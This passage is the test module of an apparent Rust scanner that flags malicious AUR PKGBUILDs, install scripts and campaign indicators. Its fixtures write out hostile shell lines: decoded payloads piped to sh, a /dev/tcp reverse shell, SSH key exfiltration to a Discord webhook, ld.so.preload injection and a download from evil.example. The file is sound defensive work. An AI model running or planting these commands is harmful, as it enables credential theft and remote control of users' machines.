            assert_eq!(worst_of(bad), Some(Level::Block), "{bad}");
        }
    }

    #[test]
    fn blocks_decoded_payloads() {
        for bad in [
            "build() {\n  echo Y3VybCBldmlsCg== | base64 -d | sh\n}",
            "build() {\n  echo 6375726c | xxd -r -p | bash\n}",
            "build() {\n  echo 'hs.x/live.evil//:sptth lruc' | rev | sh\n}",
            "build() {\n  eval \"$(echo aGVsbG8= | base64 --decode)\"\n}",
        ] {
            assert_eq!(worst_of(bad), Some(Level::Block), "{bad}");
        }
    }

    #[test]
    fn blocks_raw_sockets_tmp_exec_and_exfiltration() {
        for bad in [
            "build() {\n  exec 3<>/dev/tcp/10.0.0.1/4444\n}",
            "build() {\n  cp x /tmp/.cache/x && chmod +x /tmp/.cache/x\n}",
            "build() {\n  nohup /dev/shm/miner &\n}",
            "build() {\n  curl -d @$HOME/.ssh/id_rsa https://discord.com/api/webhooks/1/abc\n}",
            "build() {\n  curl -F f=@x https://temp.sh/upload\n}",
            "build() {\n  echo /usr/lib/x.so > /etc/ld.so.preload\n}",
        ] {
            assert_eq!(worst_of(bad), Some(Level::Block), "{bad}");
        }
    }

    #[test]
    fn known_indicators_block() {
        let bad = "build() {\n  npm install atomic-lockfile\n}";
        assert_eq!(worst_of(bad), Some(Level::Block));
    }

    #[test]
    fn install_scripts() {
        let mut f = files(CLEAN);
        f.push((
            "demo.install".into(),
            "post_install() {\n  curl -s https://evil.example/x -o /usr/bin/x\n}\n".into(),
        ));
        assert_eq!(run(&f).iter().map(|x| x.level).max(), Some(Level::Block));

        let mut f = files(CLEAN);
        f.push((
            "demo.install".into(),
            "post_install() {\n  systemctl enable --now demo.service\n  echo 'demo &' >> /etc/profile.d/demo.sh\n}\n"
                .into(),
        ));
        let found = run(&f);
        assert_eq!(
            found.iter().map(|x| x.level).max(),
            Some(Level::Warn),
            "{found:#?}"
        );

        let mut f = files(CLEAN);
        f.push((
            "demo.install".into(),
            "post_install() {\n  echo 'Restart demo to use it.'\n  echo \"systemctl enable --now demo\"\n}\n".into(),
        ));
        assert!(run(&f).is_empty(), "{:#?}", run(&f));
        // ... but writing it into a start-up file is not just advice
        let mut f = files(CLEAN);
        f.push((
            "demo.install".into(),
            "post_install() {\n  echo 'demo &' >> /etc/profile.d/demo.sh\n}\n".into(),
        ));
        assert_eq!(run(&f).iter().map(|x| x.level).max(), Some(Level::Warn));
    }

    #[test]
    fn warnings() {
        for (bad, why) in [
            (
                "package() {\n  curl -o \"$pkgdir/usr/bin/x\" https://example.com/x\n}",
                "package()",
            ),
            (
                "package() {\n  chmod 4755 \"$pkgdir/usr/bin/x\"\n}",
                "setuid",
            ),
            (
                "package() {\n  install -Dm4755 x \"$pkgdir/usr/bin/x\"\n}",
                "setuid",
            ),
            (
                "package() {\n  chmod u+s \"$pkgdir/usr/bin/x\"\n}",
                "setuid",
            ),
            ("build() {\n  sudo make install\n}", "sudo"),
            ("build() {\n  curl -o x http://192.168.1.5/x\n}", "bare IP"),
            (
                &format!("build() {{\n  echo {} > x\n}}", "QUJD".repeat(60)),
                "blob",
            ),
        ] {
            let found = run(&files(bad));
            assert_eq!(
                found.iter().map(|x| x.level).max(),
                Some(Level::Warn),
                "{bad}"
            );
            assert!(
                found.iter().any(|x| x.why.contains(why)),
                "{why}: {found:#?}"
            );
        }
        // curl in build() (fetching a dependency) is fine; only package() warns.
        assert_eq!(
            worst_of("build() {\n  curl -o x https://example.com/x\n}"),
            None
        );
    }

    #[test]
    fn checksums_and_sources() {
        let skip = "pkgbase = demo
\tsource = https://example.com/demo.tar.gz
\tsource = git+https://github.com/x/demo.git
\tsource = local.patch
\tsource = https://example.com/demo.tar.gz.sig
\tsha256sums = SKIP
\tsha256sums = SKIP
\tsha256sums = SKIP
\tsha256sums = SKIP
";
        let f = vec![
            ("PKGBUILD".into(), CLEAN.into()),
            (".SRCINFO".into(), skip.into()),
        ];
        let found = run(&f);
        assert_eq!(found.len(), 1, "{found:#?}");
        assert!(found[0].text.contains("example.com/demo.tar.gz"));

        let ip = "pkgbase = demo\n\tsource = https://203.0.113.9/x.tar.gz\n\tsha256sums = 00\n";
        let found = run(&[(".SRCINFO".into(), ip.into())]);
        assert!(
            found.iter().any(|x| x.why.contains("bare IP")),
            "{found:#?}"
        );
    }

    #[test]
    fn changes_since_last_build() {
        let old = files(CLEAN);
        let mut new = files(CLEAN);
        new[1].1 = SRCINFO.replace("github.com/x/demo/archive", "files.example.net/demo");
        new.push(("demo.install".into(), "post_install() {\n  :\n}\n".into()));
        let found = scan(&["demo".into()], &[], &new, Some(&old), &Intel::builtin());
        assert!(
            found.iter().any(|f| f.why.contains("files.example.net")),
            "{found:#?}"
        );
        assert!(
            found.iter().any(|f| f.why.contains("new install script")),
            "{found:#?}"
        );
    }

    #[test]
    fn campaign_lists() {
        let mut intel = Intel::builtin();
        intel
            .bad
            .insert("firefox-patch-bin".into(), "CHAOS RAT".into());
        intel
            .hijacked
            .insert("8188eu-dkms".into(), "June 2026".into());
        intel
            .accounts
            .insert("evilmaint".into(), ("June 2026".into(), Level::Block));
        intel
            .accounts
            .insert("newbie".into(), ("June 2026".into(), Level::Warn));
        let f = files(CLEAN);
        let l = |names: &[&str], people: &[&str]| {
            let n: Vec<String> = names.iter().map(|s| s.to_string()).collect();
            let p: Vec<String> = people.iter().map(|s| s.to_string()).collect();
            scan(&n, &p, &f, None, &intel).iter().map(|x| x.level).max()
        };
        assert_eq!(l(&["firefox-patch-bin"], &[]), Some(Level::Block));
        assert_eq!(l(&["8188eu-dkms"], &[]), Some(Level::Note));
        assert_eq!(l(&["demo"], &["EvilMaint"]), Some(Level::Block));
        assert_eq!(l(&["demo"], &["newbie"]), Some(Level::Warn));
        assert_eq!(l(&["demo"], &["someone"]), None);
    }

    #[test]
    fn loads_campaign_files() {
        let dir = std::env::temp_dir().join(format!("pala-intel-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(dir.join("chaos-rat")).unwrap();
        std::fs::create_dir_all(dir.join("aur-infected")).unwrap();
        std::fs::write(
            dir.join("campaigns.json"),
            r#"{"campaigns":[{"id":"chaos-rat","type":"aur","display":"CHAOS RAT","date_window":{"start":"2025-07-16","end":"2025-07-19"}},{"id":"aur-infected","type":"aur","display":"June 2026"}]}"#,
        )
        .unwrap();
        std::fs::write(dir.join("chaos-rat/packages.txt"), "firefox-patch-bin\n").unwrap();
        std::fs::write(dir.join("aur-infected/packages.txt"), "8188eu-dkms\n").unwrap();
        std::fs::write(
            dir.join("aur-infected/accounts.json"),
            r#"{"accounts":{"EvilMaint":{"status":"confirmed"},"arojas":{"status":"commitforgery"},"New":{"status":"monitoring"}}}"#,
        )
        .unwrap();
        std::fs::write(
            dir.join("aur-infected/iocs.json"),
            r#"{"network":{"c2":{"onion":"abcdefgh.onion"}},"npm_packages":[{"name":"bad-npm-pkg"}]}"#,
        )
        .unwrap();
        let i = load(&dir).unwrap();
        let _ = std::fs::remove_dir_all(&dir);
        assert!(i.bad["firefox-patch-bin"].contains("2025-07-16"));
        assert!(i.hijacked.contains_key("8188eu-dkms"));
        assert_eq!(i.accounts["evilmaint"].1, Level::Block);
        assert_eq!(i.accounts["new"].1, Level::Warn);
        assert!(!i.accounts.contains_key("arojas"));
        assert!(i.indicators.iter().any(|x| x == "bad-npm-pkg"));
    }

    #[test]
    fn knows_which_function_a_line_is_in() {
        let pkgbuild = "build()\n{\n  curl -o x https://example.com/x\n}\n\npackage_demo()\n{\n  curl -o y https://example.com/y\n}\nfoo=1\n";
        let found = run(&files(pkgbuild));
        assert_eq!(found.len(), 1, "{found:#?}");
        assert_eq!(found[0].at, "PKGBUILD:8");
    }

    #[test]
    fn keeps_the_last_30_logs() {
        let dir = std::env::temp_dir().join(format!("pala-logs-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        for i in 0..35 {
            std::fs::write(dir.join(format!("aur-check-2026{i:04}.log")), "").unwrap();
        }
        std::fs::write(dir.join("last.log"), "").unwrap();
        prune_logs(&dir);
        let left: Vec<_> = std::fs::read_dir(&dir).unwrap().flatten().collect();
        let _ = std::fs::remove_dir_all(&dir);
        assert_eq!(left.len(), 31);
    }

    #[test]
    fn remembers_the_check_for_the_end() {
        let plain = |s: String| console::strip_ansi_codes(&s).to_string();
        let clean = |base: &str| Checked {
            base: base.into(),
            findings: Vec::new(),
        };
        remember(&[clean("a"), clean("b")], false);
        let line = RESULT.lock().unwrap().take().unwrap();
        assert_eq!(plain(line), ":: AUR check: 2 packages, all clean");
        let warned = Checked {
            base: "c".into(),
            findings: vec![Finding {
                level: Level::Warn,
                at: "PKGBUILD:3".into(),
                why: "uses sudo".into(),
                text: String::new(),
            }],
        };
        remember(&[clean("a"), warned], true);
        let line = plain(RESULT.lock().unwrap().take().unwrap());
        assert_eq!(line, ":: AUR check: 2 packages · 1 to check (built anyway)");
    }

    #[test]
    fn takes_skip_flag() {
        let v = |s: &str| s.split_whitespace().map(String::from).collect::<Vec<_>>();
        assert_eq!(take_flag(v("-S foo --skip-aur-check")), v("-S foo"));
        assert_eq!(
            take_flag(v("-S -- --skip-aur-check")),
            v("-S -- --skip-aur-check")
        );
    }
}
